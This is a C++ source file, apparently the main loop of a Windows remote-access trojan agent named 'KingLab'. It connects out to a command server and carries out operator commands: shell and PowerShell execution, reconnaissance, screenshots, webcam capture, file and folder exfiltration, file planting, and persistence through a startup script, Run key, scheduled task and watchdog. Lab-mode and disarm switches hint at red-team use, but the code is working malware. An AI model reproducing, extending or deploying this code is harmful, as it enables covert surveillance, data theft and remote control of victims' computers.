#include "config.h"
#include "network.h"
#include "auth.h"
#include "shell.h"
#include "sysinfo.h"
#include "process.h"
#include "recon.h"
#include "screenshot.h"
#include "file_transfer.h"
#include "folder_transfer.h"
#include "webcam.h"
#include "persist.h"
#include "watchdog.h"
#include "logger.h"
#include <windows.h>
#include <string>
#include <iostream>
#include <thread>
#include <chrono>
#include <sstream>

static std::string gen_id() {
    char buf[16]{};
    sprintf_s(buf, "%08x", GetTickCount());
    return buf;
}

static std::string json_escape(const std::string& s) {
    std::string o;
    o.reserve(s.size() + 16);
    for (unsigned char c : s) {
        switch (c) {
        case '\\': o += "\\\\"; break;
        case '"':  o += "\\\""; break;
        case '\n': o += "\\n"; break;
        case '\r': o += "\\r"; break;
        case '\t': o += "\\t"; break;
        default:
            if (c < 0x20) { char b[8]; sprintf_s(b, "\\u%04x", c); o += b; }
            else o += static_cast<char>(c);
        }
    }
    return o;
}

static std::string extract_str(const std::string& frame, const std::string& key) {
    std::string needle = "\"" + key + "\"";
    auto k = frame.find(needle);
    if (k == std::string::npos) return {};
    auto c = frame.find(':', k + needle.size());
    if (c == std::string::npos) return {};
    auto q1 = frame.find('"', c + 1);
    if (q1 == std::string::npos) return {};
    std::string val;
    for (size_t i = q1 + 1; i < frame.size(); ++i) {
        if (frame[i] == '\\' && i + 1 < frame.size()) {
            char n = frame[++i];
            if (n == 'n') val += '\n';
            else if (n == 'r') val += '\r';
            else if (n == 't') val += '\t';
            else if (n == '\\' || n == '"') val += n;
            else val += n;
        } else if (frame[i] == '"') {
            break;
        } else {
            val += frame[i];
        }
    }
    return val;
}

int main(int argc, char** argv) {
    AgentConfig cfg;
    std::string cfgpath = resolve_config_path();
    load_config(cfgpath, cfg);
    bool debug = false;
    bool is_watchdog = false;
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        if (a == "--host" && i + 1 < argc) cfg.host = argv[++i];
        else if (a == "--port" && i + 1 < argc) cfg.port = atoi(argv[++i]);
        else if (a == "--token" && i + 1 < argc) cfg.secret = argv[++i];
        else if (a == "--console") { AllocConsole(); debug = true; }
        else if (a == "--watchdog") is_watchdog = true;
    }
    char exe_path[MAX_PATH]{};
    GetModuleFileNameA(nullptr, exe_path, MAX_PATH);
    if (is_watchdog) {
        if (!is_disarmed()) watchdog_loop(exe_path);
        return 0;
    }
    if (is_disarmed()) return 0;
    HANDLE main_mtx = CreateMutexA(nullptr, TRUE, "Global\\KingLabMain");
    if (GetLastError() == ERROR_ALREADY_EXISTS) {
        if (main_mtx) CloseHandle(main_mtx);
        return 0;
    }
    std::string agent_id = gen_id();
    Network net;
    int delay = cfg.reconnect_initial;
    while (true) {
        if (net.connect(cfg.host, cfg.port)) {
            if (do_auth(net, cfg.secret, agent_id, cfg.host)) {
                delay = cfg.reconnect_initial;
                log_line("authenticated " + agent_id);
                if (debug) std::cout << "[+] authenticated " << agent_id << std::endl;
                while (net.connected()) {
                    std::string frame;
                    if (!net.recv_frame(frame)) break;
                    if (debug) std::cout << "[<] " << frame.substr(0, 180) << std::endl;

                    if (frame.find("\"ping\"") != std::string::npos) {
                        net.send_frame("{\"type\":\"pong\"}");
                        continue;
                    }

                    std::string mode = extract_str(frame, "mode");
                    std::string cmd  = extract_str(frame, "cmd");
                    if (mode.empty()) {
                        if (cmd == "sysinfo" || cmd == "pslist" || cmd == "recon" || cmd == "screenshot" || cmd == "persist")
                            mode = cmd;
                        else if (!cmd.empty())
                            mode = "cmd";
                    }

                    std::string out;
                    if (mode == "sysinfo") {
                        out = get_sysinfo();
                    } else if (mode == "pslist") {
                        out = list_processes();
                    } else if (mode == "recon") {
                        out = recon();
                    } else if (mode == "kill") {
                        unsigned long pid = std::strtoul(cmd.c_str(), nullptr, 10);
                        out = kill_pid(pid) ? "killed" : "kill failed";
                    } else if (mode == "persist") {
                        if (cfg.lab_test_mode && !cfg.persistence_enabled) {
                            out = "persist blocked: lab_test_mode";
                        } else {
                            bool a = install_startup_bat("@echo off\r\nstart \"\" \"" + std::string(exe_path) + "\"");
                            bool b = install_run_key(exe_path);
                            bool c = install_scheduled_task(exe_path);
                            if (cfg.watchdog_enabled) launch_watchdog(exe_path);
                            out = std::string("startup=") + (a?"ok":"fail") +
                                  " registry=" + (b?"ok":"fail") +
                                  " task_logon=" + (c?"ok":"fail") +
                                  " task_watch=" + (c?"ok":"fail") +
                                  " watchdog=" + (cfg.watchdog_enabled?"started":"disabled");
                        }
                    } else if (mode == "unpersist") {
                        unpersist_all();
                        out = "unpersist ok";
                    } else if (mode == "panic") {
                        unpersist_all();
                        write_disarmed_marker();
                        net.send_frame("{\"type\":\"result\",\"output\":\"panic executed\"}");
                        Sleep(200);
                        ExitProcess(0);
                    } else if (mode == "webcam_photo" || mode == "webcam_video") {
                        WebcamResult wr = (mode == "webcam_photo") ? capture_webcam_photo() : capture_webcam_video(5);
                        if (!wr.ok) {
                            out = "webcam failed: " + wr.error;
                        } else {
                            auto b64 = download_file_b64(wr.path);
                            DeleteFileA(wr.path.c_str());
                            if (b64.empty()) out = "webcam send failed";
                            else {
                                std::string ext = (mode == "webcam_photo") ? ".jpg" : ".mp4";
                                std::string resp = "{\"type\":\"result\",\"file_b64\":\"" + b64 + "\",\"filename\":\"webcam_" + agent_id + ext + "\",\"output\":\"" + mode + "\"}";
                                net.send_frame(resp);
                                continue;
                            }
                        }
                    } else if (mode == "screenshot") {
                        auto b64 = capture_screenshot_b64();
                        std::string resp = "{\"type\":\"result\",\"file_b64\":\"" + b64 + "\",\"filename\":\"shot_" + agent_id + ".bmp\",\"output\":\"screenshot\"}";
                        net.send_frame(resp);
                        continue;
                    } else if (mode == "folder_download") {
                        if (debug) std::cout << "[folder] " << cmd << std::endl;
                        auto zip = zip_folder(cmd);
                        if (zip.empty()) {
                            out = "folder zip failed: " + cmd;
                        } else {
                            auto b64 = download_file_b64(zip);
                            DeleteFileA(zip.c_str());
                            if (b64.empty()) out = "folder send failed";
                            else {
                                std::string fname = cmd;
                                auto slash = fname.find_last_of("\\/");
                                if (slash != std::string::npos) fname = fname.substr(slash + 1);
                                if (fname.empty()) fname = "folder";
                                std::string resp = "{\"type\":\"result\",\"file_b64\":\"" + b64 + "\",\"filename\":\"" + json_escape(fname) + ".zip\",\"output\":\"folder_download\"}";
                                net.send_frame(resp);
                                continue;
                            }
                        }
                    } else if (mode == "folder_upload") {
                        auto chunk = extract_str(frame, "chunk_b64");
                        auto dest = extract_str(frame, "filename");
                        if (dest.empty()) dest = cmd;
                        char tmp[MAX_PATH]{};
                        GetTempPathA(MAX_PATH, tmp);
                        std::string zpath = std::string(tmp) + "up_" + std::to_string(GetTickCount()) + ".zip";
                        bool ok = upload_chunk(zpath, chunk, false);
                        if (ok) {
                            ok = unzip_to(zpath, dest);
                            DeleteFileA(zpath.c_str());
                        }
                        out = ok ? ("folder upload ok: " + dest) : ("folder upload failed: " + dest);
                    } else if (mode == "download") {
                        if (debug) std::cout << "[download] path=[" << cmd << "]" << std::endl;
                        auto b64 = download_file_b64(cmd);
                        if (b64.empty()) {
                            out = "download failed: " + cmd;
                        } else {
                            std::string fname = cmd;
                            auto slash = fname.find_last_of("\\/");
                            if (slash != std::string::npos) fname = fname.substr(slash + 1);
                            if (fname.empty()) fname = "download.bin";
                            std::string resp = "{\"type\":\"result\",\"file_b64\":\"" + b64 + "\",\"filename\":\"" + json_escape(fname) + "\",\"output\":\"download ok\"}";
                            net.send_frame(resp);
                            continue;
                        }
                    } else if (mode == "upload") {
                        auto chunk = extract_str(frame, "chunk_b64");
                        auto fname = extract_str(frame, "filename");
                        if (fname.empty()) fname = cmd;
                        bool ok = upload_chunk(fname, chunk, false);
                        out = ok ? ("upload ok: " + fname) : ("upload failed: " + fname);
                    } else if (mode == "ps_enc") {
                        out = run_ps_encoded(cmd);
                    } else if (mode == "ps") {
                        out = run_ps(cmd);
                    } else if (mode == "cmd" || mode == "exec") {
                        if (cmd.rfind("cmd ", 0) == 0) cmd = cmd.substr(4);
                        if (cmd.rfind("ps ", 0) == 0) { out = run_ps(cmd.substr(3)); }
                        else out = run_cmd(cmd.empty() ? "whoami" : cmd);
                    } else {
                        out = "unknown mode: " + mode;
                    }

                    std::string resp = "{\"type\":\"result\",\"output\":\"" + json_escape(out) + "\"}";
                    net.send_frame(resp);
                    if (debug) std::cout << "[>] " << out.substr(0, 80) << std::endl;
                }
            }
            net.disconnect();
        }
        std::this_thread::sleep_for(std::chrono::seconds(delay));
        delay = std::min(static_cast<int>(delay * cfg.reconnect_mult), cfg.reconnect_max);
    }
    if (main_mtx) CloseHandle(main_mtx);
    return 0;
}
